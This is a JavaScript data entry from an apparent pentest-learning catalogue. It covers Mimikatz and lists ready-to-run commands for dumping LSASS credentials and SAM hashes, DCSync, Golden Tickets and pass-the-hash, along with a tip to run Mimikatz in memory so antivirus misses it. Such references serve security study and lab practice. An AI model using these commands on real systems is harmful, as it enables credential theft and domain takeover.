// ============================================================
// NullPath Tool — Mimikatz (Tier 2)
// ============================================================
import { ToolCategory, ToolTier, Difficulty, HTBFrequency } from '../schema.js';

export default {
  id: 'mimikatz',
  name: 'Mimikatz',
  category: ToolCategory.ACTIVE_DIRECTORY,
  tier: ToolTier.TIER_2,
  platforms: ['Windows'],
  website: 'https://github.com/gentilkiwi/mimikatz',
  github: 'https://github.com/gentilkiwi/mimikatz',
  whatItIs: {
    oneLiner: 'Windows credential extraction — dump passwords, hashes, tickets from memory.',
    longDescription: 'Mimikatz extracts plaintext passwords, NTLM hashes, and Kerberos tickets from Windows memory (LSASS process). It also creates Golden/Silver tickets and performs pass-the-hash, pass-the-ticket, and DCSync attacks. The most famous post-exploitation tool in existence.',
    keyCapabilities: ['Dump plaintext passwords from LSASS', 'Extract NTLM hashes', 'Kerberos ticket extraction and injection', 'Golden Ticket and Silver Ticket creation', 'DCSync attack (domain replication)', 'Pass-the-hash and pass-the-ticket'],
  },
  installation: { methods: [{ platform: 'Windows', command: 'Download from GitHub releases (detected by every AV)', notes: 'Requires admin/SYSTEM. Use Invoke-Mimikatz for in-memory execution.' }], verifyCommand: 'mimikatz.exe "exit"', requiredPrivileges: 'Administrator/SYSTEM' },
  coreConcepts: [{ name: 'Modules', items: [
    { flag: 'privilege::debug', name: 'Debug Privilege', description: 'Enable SeDebugPrivilege (required first)', difficulty: Difficulty.BEGINNER },
    { flag: 'sekurlsa::logonpasswords', name: 'Logon Passwords', description: 'Dump all cached credentials (plaintext + hashes)', difficulty: Difficulty.BEGINNER },
    { flag: 'lsadump::sam', name: 'SAM Dump', description: 'Dump local SAM database', difficulty: Difficulty.BEGINNER },
    { flag: 'lsadump::dcsync', name: 'DCSync', description: 'Replicate DC to get any user hash', difficulty: Difficulty.INTERMEDIATE },
    { flag: 'kerberos::golden', name: 'Golden Ticket', description: 'Create Golden Ticket with krbtgt hash', difficulty: Difficulty.ADVANCED },
    { flag: 'sekurlsa::tickets', name: 'Kerberos Tickets', description: 'Export cached Kerberos tickets', difficulty: Difficulty.INTERMEDIATE },
  ]}],
  beginnerUsage: [
    { title: 'Dump All Credentials', command: 'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"', explanation: 'Dump plaintext passwords and NTLM hashes from memory. Requires admin.' },
    { title: 'SAM Hash Dump', command: 'mimikatz.exe "privilege::debug" "lsadump::sam" "exit"', explanation: 'Extract local account hashes from SAM.' },
    { title: 'DCSync Attack', command: 'mimikatz.exe "lsadump::dcsync /domain:domain.local /user:krbtgt" "exit"', explanation: 'Get krbtgt hash for Golden Ticket. Needs domain admin or replication rights.' },
  ],
  intermediateUsage: [
    { title: 'Golden Ticket', command: 'mimikatz.exe "kerberos::golden /user:Administrator /domain:domain.local /sid:S-1-5-21-... /krbtgt:HASH /ptt" "exit"', explanation: 'Create and inject a Golden Ticket for persistent domain access.' },
    { title: 'Pass-the-Hash', command: 'mimikatz.exe "sekurlsa::pth /user:admin /domain:domain.local /ntlm:HASH"', explanation: 'Start process authenticated with NTLM hash.' },
  ],
  htbRecipes: [{ name: 'Post-Exploitation Credential Harvest', frequency: HTBFrequency.OCCASIONAL, difficulty: Difficulty.INTERMEDIATE, commands: [
    { step: 1, command: 'privilege::debug', description: 'Enable debug privilege' },
    { step: 2, command: 'sekurlsa::logonpasswords', description: 'Dump all credentials' },
  ], seenIn: ['Active', 'Forest'] }],
  commonMistakes: [{ mistake: 'Downloading mimikatz.exe to disk', why: 'Every AV detects mimikatz on disk.', fix: 'Use Invoke-Mimikatz for in-memory execution, or use impacket-secretsdump remotely from Linux.' }],
  seeAlso: { tools: ['impacket-secretsdump', 'crackmapexec', 'rubeus'], technologies: ['active-directory'], externalLinks: [{ name: 'Mimikatz Wiki', url: 'https://github.com/gentilkiwi/mimikatz/wiki' }] },
};
